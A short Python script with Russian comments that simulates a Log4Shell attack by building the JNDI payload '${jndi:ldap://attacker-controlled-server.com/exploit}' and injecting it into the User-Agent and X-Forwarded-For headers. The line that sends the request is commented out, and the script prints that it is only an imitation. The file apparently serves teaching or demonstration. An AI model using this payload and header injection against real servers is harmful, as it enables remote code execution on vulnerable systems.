import requests

def simulate_log4shell_attack(target_url):
    
    # 1. Формируем полезную нагрузку (Payload)
    # Это стандартный вид строки, которую Log4j попытался бы интерпретировать.
    # В реальной атаке здесь был бы адрес контролируемого злоумышленником LDAP-сервера.
    malicious_payload = "${jndi:ldap://attacker-controlled-server.com/exploit}"
    
    # 2. Готовим заголовки, которые часто логируются в веб-приложениях
    headers = {
        "User-Agent": malicious_payload,
        "X-Forwarded-For": malicious_payload
    }
    
    print(f"[*] Целевой URL: {target_url}")
    print(f"[*] Сформирована полезная нагрузка: {malicious_payload}")
    print("[*] Внедрение в заголовки User-Agent и X-Forwarded-For...")
    print("[!] ИМИТАЦИЯ: Запрос не отправляется, чтобы не навредить реальным системам.")
    
    # 3. Блок с реальной отправкой запроса (закомментирован для безопасности)
    try:
        # response = requests.get(target_url, headers=headers, timeout=5)
        # print(f"[*] Запрос отправлен. Код ответа: {response.status_code}")
        pass
    except Exception as e:
        print(f"[*] Ошибка (ожидаемо, так как запрос не отправляется): {e}")

    print("\n[+] Сценарий атаки сформирован.")
    print("[+] Если бы целевое приложение было уязвимо, оно бы попыталось")
    print("    выполнить JNDI-запрос к указанному серверу.")

if __name__ == "__main__":
    # Используем пример целевого URL (для имитации подойдет любой)
    simulated_target = "http://vulnerable-application.local/api/login"
    simulate_log4shell_attack(simulated_target)